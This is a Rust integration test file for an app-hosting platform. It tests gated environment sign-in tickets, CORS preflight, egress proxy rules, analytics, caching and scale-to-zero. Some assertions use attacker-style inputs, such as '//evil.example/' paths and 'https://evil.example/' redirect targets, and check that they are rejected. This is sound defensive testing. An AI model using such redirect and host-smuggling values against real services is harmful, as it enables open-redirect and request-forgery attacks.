        let mut r = Request::builder().method("OPTIONS").uri(path).header("host", h.as_str()).header("origin", "https://app.acme.com");
        if preflight {
            r = r.header("access-control-request-method", "POST");
        }
        let public = w.public.clone();
        async move { public.oneshot(r.body(Body::empty()).unwrap()).await.unwrap().status() }
    };
    assert_eq!(options("/api/orders", true).await, StatusCode::OK, "to the app");
    assert_eq!(options("/admin", true).await, StatusCode::UNAUTHORIZED, "another path meets the gate");
    assert_eq!(options("/api/orders", false).await, StatusCode::UNAUTHORIZED, "an OPTIONS that isn't a preflight meets the gate");
    // Its owner reads a page past the gate (an agent checking what it deployed).
    let (st, page) = call(&w.api, "GET", &format!("{env}/fetch?path=/pages/home%3Fx%3D1"), None).await;
    let body: Value = serde_json::from_str(page["body"].as_str().unwrap_or("")).unwrap_or(Value::Null);
    assert_eq!((st, page["status"].as_u64(), &body["path"], &page["truncated"]), (StatusCode::OK, Some(200), &json!("/pages/home"), &json!(false)), "{page}");
    assert_eq!(call(&w.api, "GET", &format!("{env}/fetch?path=//evil.example/"), None).await.0, StatusCode::BAD_REQUEST);
}

/// Signing in to an environment: a page load with no session goes to roll's dashboard; a person
/// signed in there gets a one-use ticket to a page at one of the environment's names (a token
/// gets none); the ticket opens a host-only session, which the app never sees; changing the
/// environment's access ends it, and so does the person losing the project.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_signed_in_person_gets_into_a_gated_environment() {
    let w = world_with(|c| {
        c.web_url = Some("https://roll.test".into());
        c.visitor_recheck = Duration::ZERO;
    })
    .await;
    struct Allowed(std::sync::atomic::AtomicBool, std::sync::atomic::AtomicBool);
    impl apps_control::integrations::Visitors for Allowed {
        fn may_open(&self, user: &str, _project: &str) -> bool {
            user == "usr_ada" && self.0.load(std::sync::atomic::Ordering::SeqCst)
        }
        fn session_live(&self, _user: &str, session: &str) -> bool {
            session == "ses_1" && self.1.load(std::sync::atomic::Ordering::SeqCst)
        }
    }
    let allowed = Arc::new(Allowed(true.into(), true.into()));
    w.apps.set_visitors(allowed.clone());
    let (svc, _) = image_service(&w, "admin", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    let env = format!("/v1/apps/services/{id}/environments/production");
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"access": {"signed_in": true}}))).await;
    assert_eq!((st, &e["private"], &e["signed_in"]), (StatusCode::OK, &json!(true), &json!(true)), "{e}");
    let get = |path: String, cookie: Option<String>, html: bool| {
        let mut r = Request::builder().uri(path).header("host", h.clone());
        if html {
            r = r.header("accept", "text/html");
        }
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(r.body(Body::empty()).unwrap()).await.unwrap();
            let (st, hd) = (resp.status(), resp.headers().clone());
            let b = resp.into_body().collect().await.unwrap().to_bytes();
            (st, hd, serde_json::from_slice::<Value>(&b).unwrap_or(Value::Null))
        }
    };
    let (st, hd, _) = get("/dash?x=1".into(), None, true).await;
    assert_eq!(st, StatusCode::FOUND);
    let to = format!("http://{h}/dash?x=1");
    let q = |v: &str| percent_encoding::utf8_percent_encode(v, percent_encoding::NON_ALPHANUMERIC).to_string();
    let location = hd["location"].to_str().unwrap().to_string();
    let (head, binding) = location.split_once("&state=").unwrap();
    assert_eq!(head, format!("https://roll.test/app/apps/visit?service={}&env=production&to={}", q(&id), q(&to)));
    // The browser this began in holds the state whose SHA-256 the ticket is bound to.
    let state = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert!(state.starts_with("roll_visit_state_production=") && binding.len() == 64, "{state} {binding}");
    let binding = binding.to_string();
    assert_eq!(get("/api".into(), None, false).await.0, StatusCode::UNAUTHORIZED, "an API call isn't sent to sign in");
    // A ticket, for a person only, to the environment's own names only.
    let ask = |user: Option<&str>, to: String| {
        let mut req = Request::builder().method("POST").uri(format!("{env}/visit")).header("content-type", "application/json").body(Body::from(json!({ "to": to, "state": binding }).to_string())).unwrap();
        if let Some(u) = user {
            req.extensions_mut().insert(roll_auth::SignedIn { user: u.into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() });
        }
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    assert_eq!(ask(None, to.clone()).await.0, StatusCode::FORBIDDEN);
    assert_eq!(ask(Some("usr_ada"), "https://evil.example/".into()).await.0, StatusCode::BAD_REQUEST);
    // Under the project's active preview domain: its own label only (roll previews' team access).
    let pd = format!("/v1/apps/projects/{}/preview-domain", w.project);
    let (_, d) = call(&w.api, "POST", &pd, Some(json!({"hostname": "*.preview.acme.dev"}))).await;
    w.dns.add("_roll-challenge.preview.acme.dev", "TXT", d["token"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &format!("{pd}/verify"), None).await.1["status"], "active");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"preview_host": "admin-pr1"}))).await.0, StatusCode::OK);
    let (st, t) = ask(Some("usr_ada"), "https://admin-pr1.preview.acme.dev/dash".into()).await;
    let landing = url::Url::parse(t["url"].as_str().unwrap_or("")).unwrap();
    assert_eq!((st, landing.host_str(), landing.path()), (StatusCode::OK, Some("admin-pr1.preview.acme.dev"), "/__roll/visit"), "{t}");
    assert_eq!(ask(Some("usr_ada"), "https://someone-else.preview.acme.dev/dash".into()).await.0, StatusCode::BAD_REQUEST, "a label it doesn't hold");
    // Opened there: a session on the preview host, and the app's page answered.
    let at_preview = |path: String, cookie: String| {
        let r = Request::builder().uri(path).header("host", "admin-pr1.preview.acme.dev").header("accept", "text/html").header("cookie", cookie).body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(r).await.unwrap();
            (resp.status(), resp.headers().clone())
        }
    };
    let (st, hd) = at_preview(landing[url::Position::BeforePath..].to_string(), state.clone()).await;
    assert_eq!(st, StatusCode::FOUND, "{hd:?}");
    let preview_session = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert_eq!(at_preview("/dash".into(), preview_session).await.0, StatusCode::OK);
    // Its label under another project's active preview domain names nothing of it.
    let p2 = w.apps.deps.workspace.as_ref().unwrap().create("", "other", "", None).unwrap().id;
    let pd2 = format!("/v1/apps/projects/{p2}/preview-domain");
    let (_, d2) = call(&w.api, "POST", &pd2, Some(json!({"hostname": "*.other.dev"}))).await;
    w.dns.add("_roll-challenge.other.dev", "TXT", d2["token"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &format!("{pd2}/verify"), None).await.1["status"], "active");
    assert_eq!(ask(Some("usr_ada"), "https://admin-pr1.other.dev/dash".into()).await.0, StatusCode::BAD_REQUEST, "another project's domain");
    // The ticket goes to the environment's own scheme and port, whatever `to` names: never over
    // another scheme, nor to whatever listens on another port of the address.
    let origin = svc["environments"][0]["url"].as_str().unwrap().trim_end_matches('/').to_string();
    let (_, t) = ask(Some("usr_ada"), format!("https://{h}:9999/dash?x=1")).await;
    assert!(t["url"].as_str().unwrap().starts_with(&format!("{origin}/__roll/visit?ticket=")), "{t} vs {origin}");
    // Its link handed to another browser (one without the state) opens nothing.
    let (_, t) = ask(Some("usr_ada"), to.clone()).await;
    let url = t["url"].as_str().unwrap();
    assert_eq!(get(url[url.find("/__roll/visit").unwrap()..].to_string(), None, true).await.0, StatusCode::UNAUTHORIZED, "only in the browser it began in");
    let (st, t) = ask(Some("usr_ada"), to.clone()).await;
    assert_eq!(st, StatusCode::OK, "{t}");
    let url = t["url"].as_str().unwrap();
    let path = &url[url.find("/__roll/visit").unwrap()..];
    let (st, hd, _) = get(path.to_string(), Some(state.clone()), true).await;
    assert_eq!((st, hd["location"].to_str().unwrap()), (StatusCode::FOUND, "/dash?x=1"));
    let set = hd["set-cookie"].to_str().unwrap().to_string();
    assert!(set.contains("HttpOnly") && set.contains("Max-Age=43200"), "{set}");
    let session = set.split(';').next().unwrap().to_string();
    assert_eq!(get(path.to_string(), Some(state.clone()), true).await.0, StatusCode::UNAUTHORIZED, "a ticket opens once");
    let (st, _, body) = get("/dash".into(), Some(format!("{session}; theirs=1; roll_access_production=a-shared-token")), true).await;
    assert_eq!((st, body["cookie"].as_str()), (StatusCode::OK, Some("theirs=1")), "the app never sees roll's cookie: {body}");
    assert_eq!(ask(Some("usr_bob"), to.clone()).await.0, StatusCode::FORBIDDEN, "someone who can't open the project gets no ticket");
    // The person loses the project: their session ends at the next look.
    allowed.0.store(false, std::sync::atomic::Ordering::SeqCst);
    assert_eq!(get("/dash".into(), Some(session.clone()), true).await.0, StatusCode::FOUND);
    allowed.0.store(true, std::sync::atomic::Ordering::SeqCst);
    assert_eq!(get("/dash".into(), Some(session), true).await.0, StatusCode::FOUND, "it ended for good");
    // New access, new sign-in.
    let (_, t) = ask(Some("usr_ada"), to.clone()).await;
    let url = t["url"].as_str().unwrap();
    let (_, hd, _) = get(url[url.find("/__roll/visit").unwrap()..].to_string(), Some(state.clone()), true).await;
    let session = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert_eq!(get("/dash".into(), Some(session.clone()), true).await.0, StatusCode::OK);
    // The roll login that let them in ends (signed out, or revoked): so does the session.
    allowed.1.store(false, std::sync::atomic::Ordering::SeqCst);
    assert_eq!(get("/dash".into(), Some(session.clone()), true).await.0, StatusCode::FOUND, "a revoked login's session ends");
    allowed.1.store(true, std::sync::atomic::Ordering::SeqCst);
    let (_, t) = ask(Some("usr_ada"), to.clone()).await;
    let url = t["url"].as_str().unwrap();
    let (_, hd, _) = get(url[url.find("/__roll/visit").unwrap()..].to_string(), Some(state.clone()), true).await;
    let session = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    call(&w.api, "PUT", &env, Some(json!({"access": {"signed_in": true}}))).await;
    assert_eq!(get("/dash".into(), Some(session), true).await.0, StatusCode::FOUND);
}

/// A new error tells someone: the first time a fingerprint appears it's an `error.new` event
/// (its type, never its message), once ever; another error is another.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_new_error_is_an_event_once() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let live = w.apps.live(&id, "production");
    let log = w.apps.logs.sink(format!("env:{id}/production"), apps_control::logs::Stream::Stderr).instance("roll-apps-x-0", "dep_x");
    let trace = |err: &str, line: u32| ["Traceback (most recent call last):".to_string(), format!("  File \"/app/pay.py\", line {line}, in charge"), format!("{err}: card 4242424242424242 declined")];
    let news = || async {
        call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "error.new").cloned().collect::<Vec<_>>()
    };
    w.apps.note_new_errors(&live).await;
    for l in trace("ValueError", 9) {
        log.line(l);
    }
    w.apps.note_new_errors(&live).await;
    let first = news().await;
    assert_eq!(first.len(), 1, "{first:?}");
    assert_eq!(first[0]["data"]["name"], "ValueError");
    assert!(!first[0].to_string().contains("4242424242424242"), "never the message: {}", first[0]);
    // The same error at another line: no second event, one group (Cloud Run's Error Reporting:
    // a trace's lines are one error), the newest its sample.
    for l in trace("ValueError", 42) {
        log.line(l);
    }
    w.apps.note_new_errors(&live).await;
    assert_eq!(news().await.len(), 1);
    let errors = format!("/v1/apps/services/{id}/environments/production/errors");
    let (st, e) = call(&w.api, "GET", &format!("{errors}?minutes=60"), None).await;
    let g = &e["groups"][0];
    assert_eq!((st, g["kind"].as_str(), g["count"].as_u64()), (StatusCode::OK, Some("python"), Some(2)), "{e}");
    assert!(g["sample"].as_str().is_some_and(|s| s.contains("line 42")), "the newest is the sample: {e}");
    for l in trace("KeyError", 9) {
        log.line(l);
    }
    w.apps.note_new_errors(&live).await;
    assert_eq!(news().await.len(), 2);
    // Its lifecycle (Cloud Run Error Reporting's): resolved, it's said again when it comes back;
    // muted, never.
    let fp = first[0]["data"]["fingerprint"].as_str().unwrap().to_string();
    let (st, v) = call(&w.api, "PATCH", &format!("{errors}/{fp}"), Some(json!({"state": "resolved"}))).await;
    assert_eq!((st, &v["state"]), (StatusCode::OK, &json!("resolved")), "{v}");
    assert_eq!(call(&w.api, "PATCH", &format!("{errors}/nope"), Some(json!({"state": "muted"}))).await.0, StatusCode::NOT_FOUND);
    let regressed = || async {
        call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "error.regressed").cloned().collect::<Vec<_>>()
    };
    // Back only from a line after the millisecond it was resolved in.
    let resolved = code_sql::now_ms();
    while code_sql::now_ms() <= resolved {
        tokio::task::yield_now().await;
    }
    for l in trace("ValueError", 9) {
        log.line(l);
    }
    w.apps.note_new_errors(&live).await;
    assert_eq!(regressed().await.len(), 1, "back after it was resolved");
    let (_, listed) = call(&w.api, "GET", &format!("{errors}?minutes=60"), None).await;
    let g = listed["groups"].as_array().unwrap().iter().find(|g| g["fingerprint"] == fp.as_str()).cloned().unwrap();
    assert_eq!((&g["state"], &g["first_deployment"]), (&json!("open"), &json!("dep_x")), "{g}");
    call(&w.api, "PATCH", &format!("{errors}/{fp}"), Some(json!({"state": "muted"}))).await;
    for l in trace("ValueError", 9) {
        log.line(l);
    }
    w.apps.note_new_errors(&live).await;
    assert_eq!(regressed().await.len(), 1, "muted: never said");
}

/// Egress rules: an environment with `egress` `roll` runs on a network with no route out, its
/// listed hosts through its proxy (the variables HTTP clients read, the project's services
/// reached directly), what the proxy refused shown; hosts need `roll` and are names; until a
/// deploy makes it so, the environment needs one; opened again, the next deploy is back on the
/// project's network.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn closed_egress_runs_on_its_own_network_with_a_proxy() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"egress": {"mode": "roll", "hosts": ["*"]}}))).await.0, StatusCode::BAD_REQUEST, "not every host");
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"egress": {"mode": "roll", "hosts": ["API.Stripe.com", "*.sentry.io"]}}))).await;
    assert_eq!((st, &e["egress"]), (StatusCode::OK, &json!({"mode": "roll", "hosts": ["*.sentry.io", "api.stripe.com"]})), "{e}");
    assert_eq!(call(&w.api, "GET", &env, None).await.1["needs_deploy"], true, "what runs still has the open network");
    // The live deployment's running instance (the one before may still be draining).
    let live = |w: &World, dep: &str| {
        let name = w.fake.instances(&id).into_iter().find(|(_, d, s)| d == dep && *s == apps_control::runtime::fake::FakeState::Running).map(|(n, _, _)| n).expect("a running instance");
        w.fake.spec(&name).unwrap()
    };
    let (_, r) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    let spec = live(&w, r["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "GET", &env, None).await.1["needs_deploy"], false);
    let closed = apps_control::closed_network_name(&w.project, "production");
    assert_eq!((spec.closed, spec.network.as_deref()), (true, Some(closed.as_str())));
    assert!(w.fake.closed_networks().contains(&closed));
    let var = |k: &str| spec.vars.iter().find(|(n, _)| n == k).map(|(_, v)| v.clone());
    let hosts = vec!["*.sentry.io".to_string(), "api.stripe.com".to_string()];
    assert_eq!(var("HTTPS_PROXY"), Some(apps_control::runtime::egress::proxy_url(&closed, &hosts)));
    assert!(var("NO_PROXY").is_some_and(|n| n.split(',').any(|h| h == "api")), "the project's services are reached directly: {:?}", var("NO_PROXY"));
    assert_eq!(w.fake.proxies.lock().last().map(|(n, h)| (n.clone(), h.clone())), Some((closed.clone(), hosts)));
    w.fake.refuse("evil.example.com", false);
    w.fake.refuse("internal.example.com", true);
    assert_eq!(call(&w.api, "GET", &env, None).await.1["egress_refused"], json!([{"host": "evil.example.com"}, {"host": "internal.example.com", "private": true}]));
    // Opened: the next deploy is back on the project's network, with no proxy.
    let (_, e) = call(&w.api, "PUT", &env, Some(json!({"egress": null}))).await;
    assert_eq!(e["egress"], json!({"mode": "open", "hosts": []}), "{e}");
    let (_, r) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    let spec = live(&w, r["id"].as_str().unwrap());
    assert_eq!((spec.closed, spec.network), (false, Some(apps_control::network_name(&w.project, "production"))));
    assert!(!spec.vars.iter().any(|(k, _)| k == "HTTPS_PROXY"));
}

/// Visitors and page views from the access log: page loads only (not an API's calls), a visitor
/// an address and browser a day, the referring site's host (never its own), the edge's country.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn analytics_count_page_views_and_visitors() {
    let w = world().await;
    let (svc, _) = image_service(&w, "site", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    let visit = |path: &'static str, ua: &'static str, html: bool, referer: Option<String>| {
        let mut r = Request::builder().uri(path).header("host", h.clone()).header("user-agent", ua).header("cf-ipcountry", "DE");
        r = r.header("accept", if html { "text/html,application/xhtml+xml" } else { "application/json" });
        if let Some(rf) = referer {
            r = r.header("referer", rf);
        }
        let req = r.body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move { public.oneshot(req).await.unwrap().status() }
    };
    assert_eq!(visit("/", "browser-a", true, Some("https://news.example.com/item?id=1".into())).await, StatusCode::OK);
    visit("/", "browser-a", true, None).await;
    visit("/about", "browser-a", true, Some(format!("http://{h}/"))).await;
    // A phone, from a campaign's link (only its utm_* are read, never the rest of the query).
    let iphone = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1";
    visit("/?utm_source=Newsletter&utm_campaign=launch&token=s3cret", iphone, true, Some("https://www.news.example.com/".into())).await;
    visit("/api/items", iphone, false, None).await;
    // Custom events (`roll.track`): kept with their bounded properties, read back by name.
    let event = |body: &'static str| {
        let req = Request::builder().method("POST").uri("/__roll/event").header("host", h.clone()).header("content-type", "application/json").body(Body::from(body)).unwrap();
        let public = w.public.clone();
        async move { public.oneshot(req).await.unwrap().status() }
    };
    assert_eq!(event(r#"{"name":"Signup","props":{"plan":"pro"},"path":"/pricing"}"#).await, StatusCode::NO_CONTENT);
    assert_eq!(event(r#"{"name":"Signup","props":{"plan":"pro"}}"#).await, StatusCode::NO_CONTENT);
    assert_eq!(event(r#"{"name":"Signup","props":{"plan":"free"}}"#).await, StatusCode::NO_CONTENT);
    assert_eq!(event(r#"{"name":"Signup","props":{"plan":{"nested":1}}}"#).await, StatusCode::BAD_REQUEST);
    let script = w.public.clone().oneshot(Request::builder().uri("/__roll/track.js").header("host", h.clone()).body(Body::empty()).unwrap()).await.unwrap();
    assert!(script.status() == StatusCode::OK && script.headers()["content-type"].to_str().unwrap().starts_with("text/javascript"));
    let mut a = Value::Null;
    for _ in 0..100 {
        a = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/analytics?minutes=60"), None).await.1;
        if a["page_views"] == 4 && a["events"][0]["count"] == 3 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!((a["page_views"].as_u64(), a["visitors"].as_u64()), (Some(4), Some(2)), "{a}");
    assert_eq!(a["pages"][0], json!({"path": "/", "views": 3, "visitors": 2}), "{a}");
    assert_eq!(a["referrers"], json!([{"host": "news.example.com", "views": 2}]), "its own host isn't a referrer: {a}");
    assert_eq!(a["countries"], json!([{"country": "DE", "views": 4}]), "{a}");
    assert_eq!(a["campaigns"], json!([{"source": "newsletter", "medium": "", "campaign": "launch", "views": 1, "visitors": 1}]), "{a}");
    assert_eq!((&a["devices"]["classes"], &a["devices"]["os"][0]), (&json!([{"class": "desktop", "views": 3}, {"class": "mobile", "views": 1}]), &json!({"os": "Other", "views": 3})), "{a}");
    assert_eq!(a["events"], json!([{"name": "Signup", "count": 3, "props": {"plan": [{"value": "pro", "count": 2}, {"value": "free", "count": 1}]}}]), "{a}");
    let access: Vec<String> = w.apps.logs.follow(&format!("http:{id}/production"), 50).0.into_iter().map(|l| l.text).collect();
    assert!(access.iter().any(|l| l.contains("\"utm\"")) && !access.iter().any(|l| l.contains("s3cret")), "the query's other parameters are never kept: {access:?}");
    // Web Vitals: turned on, pages carry roll's tag; the browser's beacons read back as p75s,
    // overall and by route.
    let req = |method: &str, path: &str, accept: &str, body: Option<String>| {
        let r = Request::builder().method(method).uri(path).header("host", h.clone()).header("accept", accept).body(body.map(Body::from).unwrap_or_else(Body::empty)).unwrap();
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(r).await.unwrap();
            (resp.status(), String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    let env = format!("/v1/apps/services/{id}/environments/production");
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"vitals": true}))).await;
    assert_eq!((st, &e["vitals"]), (StatusCode::OK, &json!(true)), "{e}");
    let (st, page) = req("GET", "/page", "text/html", None).await;
    assert!(st == StatusCode::OK && page.ends_with(r#"<script src="/__roll/vitals.js" defer></script></body></html>"#), "{page}");
    for (path, lcp) in [("/products/1", 1200), ("/products/2", 1800), ("/products/3", 3100), ("/products/4", 5200), ("/", 900)] {
        let (st, _) = req("POST", "/__roll/vitals", "*/*", Some(json!({ "path": path, "lcp": lcp, "cls": 0.01, "ttfb": 120 }).to_string())).await;
        assert_eq!(st, StatusCode::NO_CONTENT);
    }
    let (_, v) = call(&w.api, "GET", &format!("{env}/vitals?minutes=60"), None).await;
    assert_eq!((v["samples"].as_u64(), v["metrics"]["lcp"]["p75"].as_f64()), (Some(5), Some(3100.0)), "{v}");
    assert_eq!((v["routes"][0]["route"].as_str(), v["routes"][0]["samples"].as_u64()), (Some("/products/:id"), Some(4)), "{v}");
}

/// An answer its app lets a shared cache keep (`s-maxage`) is answered from the owner's cache
/// until it's stale, without reaching the app; another query is another answer, a request with
/// `Authorization` never reads it, and a new live deployment empties it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_shared_cache_answers_without_reaching_the_app() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "cached", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80}, "variables": {"FAKE_CACHE": "public, s-maxage=60"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let h = host(&svc["environments"][0]["url"]);
    let get = |path: &'static str, auth: bool| {
        let mut r = Request::builder().uri(path).header("host", h.clone());
        if auth {
            r = r.header("authorization", "Bearer x");
        }
        let req = r.body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let cache = resp.headers().get("x-roll-cache").map(|v| v.to_str().unwrap().to_string());
            assert!(!resp.headers().contains_key("cache-tag"), "an answer's cache tags are roll's");
            let body = String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
            (cache, body)
        }
    };
    let count = || async { get("/count", false).await.1.parse::<u64>().unwrap() };
    let first = get("/page-a", false).await;
    assert_eq!(first.0.as_deref(), Some("MISS"), "{first:?}");
    let before = count().await;
    let again = get("/page-a", false).await;
    assert_eq!((again.0.as_deref(), &again.1), (Some("HIT"), &first.1));
    assert_eq!(count().await, before, "the app wasn't asked");
    assert_eq!(get("/page-a?b=1", false).await.0.as_deref(), Some("MISS"), "another query, another answer");
    assert_eq!(get("/page-a", true).await.0, None, "Authorization goes past it");
    // Purged on demand (an app revalidating a page): that path's answers, then everything.
    let purge = format!("/v1/apps/services/{id}/environments/production/cache/purge");
    assert_eq!(call(&w.api, "POST", &purge, Some(json!({"paths": ["/page-*"]}))).await.1, json!({"purged": 2}));
    assert_eq!(get("/page-a", false).await.0.as_deref(), Some("MISS"));
    // By the tags its app gave it (`Cache-Tag`), whatever their case; the others stay.
    get("/page-b", false).await;
    assert_eq!(call(&w.api, "POST", &purge, Some(json!({"tags": ["PAGE-B"]}))).await.1, json!({"purged": 1}));
    assert_eq!(get("/page-a", false).await.0.as_deref(), Some("HIT"));
    assert_eq!(call(&w.api, "POST", &purge, None).await.1, json!({"purged": 1}));
    // A new live deployment's answers aren't the old one's.
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    assert_eq!(get("/page-a", false).await.0.as_deref(), Some("MISS"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_image_service_scales_to_zero_and_wakes_on_the_first_request() {
    let w = world().await;
    let (svc, d) = image_service(&w, "web", json!({"port": 80})).await;
    assert_eq!(d["status"], "active", "{d}");
    assert!(d["image"].as_str().unwrap().contains("@sha256:"), "pinned by digest: {d}");
    assert_eq!(d["image_bytes"], 48 << 20, "its image's size: {d}");
    let id = svc["id"].as_str().unwrap();
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["state"], "stopped", "health-checked at deploy, then back to zero: {env}");
    // On the project's canvas without anyone placing it.
    let ws = w.apps.deps.workspace.as_ref().unwrap();
    assert!(ws.get(roll_workspace::Scope::All, &w.project).unwrap().resources.iter().any(|r| r.r#ref == id));
    // The first request wakes it; the instance sees roll's headers.
    let (st, body) = visit(&w, &host(&env["url"]), "/hello").await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(body["path"], "/hello");
    assert!(!body["forwarded_host"].as_str().unwrap().is_empty());
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["state"], "running");
    // The cold start, in parts: the container up, then the app until it answered.
    let cold = &env["last_cold_start"];
    assert!(cold["ms"].as_u64() == Some(cold["runtime_ms"].as_u64().unwrap() + cold["app_ms"].as_u64().unwrap()) || cold["ms"].as_u64().unwrap().abs_diff(cold["runtime_ms"].as_u64().unwrap() + cold["app_ms"].as_u64().unwrap()) <= 1, "{env}");
    // Idle: suspended, then stopped by the reaper; nothing metered while asleep.
    let live = w.apps.live(id, "production");
    live.backdate(Duration::from_secs(31));
    live.tick().await;
    assert_eq!(live.state(), apps_control::model::InstanceState::Suspended);
    let (st, _) = visit(&w, &host(&env["url"]), "/").await;
    assert_eq!(st, StatusCode::OK);
    assert!(Fake::count(&w.fake.counts.resumes) >= 1, "a suspended instance resumes, it isn't started");
    live.backdate(Duration::from_secs(601));
    live.tick().await;
    live.tick().await;
    assert_eq!(live.state(), apps_control::model::InstanceState::Stopped);
    let (_, m) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/metrics?minutes=5"), None).await;
    let sum = |k: &str| m[k].as_array().unwrap().iter().map(|v| v.as_f64().unwrap()).sum::<f64>();
    assert_eq!(sum("requests"), 2.0);
    assert_eq!(sum("cold_starts"), 1.0);
    // A crowd at the sleeping service wakes one instance.
    let created = Fake::count(&w.fake.counts.creates);
    let h = host(&env["url"]);
    let crowd = futures::future::join_all((0..8).map(|_| visit(&w, &h, "/"))).await;
    assert!(crowd.iter().all(|(st, _)| *st == StatusCode::OK), "{crowd:?}");
    assert!(Fake::count(&w.fake.counts.creates) - created <= 1, "one instance woke for all of them");
    assert_eq!(w.fake.instances(id).iter().filter(|(_, _, st)| *st == FakeState::Running).count(), 1);
    // Put to sleep by hand (to stop paying now), then woken by hand.
    let running = || w.fake.instances(id).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    let (st, e) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/sleep"), None).await;
    assert_eq!((st, running()), (StatusCode::OK, 0), "{e}");
    assert_ne!(e["state"], "running", "{e}");
    let (st, e) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/wake"), None).await;
    assert_eq!((st, e["state"].as_str(), running()), (StatusCode::OK, Some("running"), 1), "{e}");
    // An unknown host is a 404 page, not an error.
    assert_eq!(visit(&w, "nope.apps.localhost", "/").await.0, StatusCode::NOT_FOUND);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_repo_service_builds_its_plan_deploys_on_push_and_rolls_back_without_a_build() {
    let w = world().await;
    let echo = json!({"FAKE_ECHO": "ROLL_GIT_COMMIT,ROLL_GIT_BRANCH,ROLL_INSTANCE"});
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"}, "variables": echo }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let first = svc["environments"][0]["latest"]["id"].as_str().unwrap().to_string();
    let d1 = settled(&w, &id, "production", &first).await;
    assert_eq!(d1["status"], "active", "{d1}");
    assert_eq!(d1["revision"], "a1a1a1a1a1a1");
    assert_eq!(d1["plan"]["provider"], "node", "{d1}");
    let steps: Vec<&str> = d1["steps"].as_array().unwrap().iter().map(|s| s["step"].as_str().unwrap()).collect();
    assert_eq!(steps, ["build", "rollout", "live"], "{d1}");
    // Its build's steps, read from BuildKit's lines: how long each took, which its cache answered.
    assert_eq!(d1["build_steps"], json!([{"name": "[1/2] FROM docker.io/library/alpine:3.20", "cached": true}, {"name": "[2/2] RUN make", "ms": 1200, "cached": false}]), "{d1}");
    // The app knows its commit, its branch and which instance it is.
